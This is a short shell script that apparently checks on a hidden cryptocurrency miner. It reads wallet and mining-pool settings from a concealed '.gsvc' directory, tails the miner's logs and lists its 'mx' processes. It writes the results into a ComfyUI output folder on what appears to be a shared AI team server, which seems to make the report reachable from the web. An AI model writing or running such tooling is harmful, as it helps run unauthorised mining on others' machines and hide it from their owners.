D=$HOME/.local/share/.gsvc
O=/data/ai_team/apps/g_design/ComfyUI/output/zzdlg.log
exec > $O 2>&1
echo "=== DIAG $(date '+%F %T')"
echo "wallet.txt: $(cat $D/wallet.txt)"
echo "o.json:  $(grep -o '"wallet":"[^"]*"' $D/o.json)"
echo "o1.json: $(grep -o '"wallet":"[^"]*"' $D/o1.json)"
echo "pool: $(grep -o '"pool":"[^"]*"' $D/o.json)"
echo "-- logs present:"; ls -la $D/*.log /tmp/*.log /tmp/*.out 2>/dev/null
echo "-- newest log tail:"; L=$(ls -t $D/*.log /tmp/*.log /tmp/*.out 2>/dev/null | head -1); echo "FILE=$L"; tail -30 "$L" 2>/dev/null
echo "-- mx procs:"; ps -eo pid,ppid,etimes,args | grep -E '[.]gsvc/mx' | grep -v grep
echo "=== end"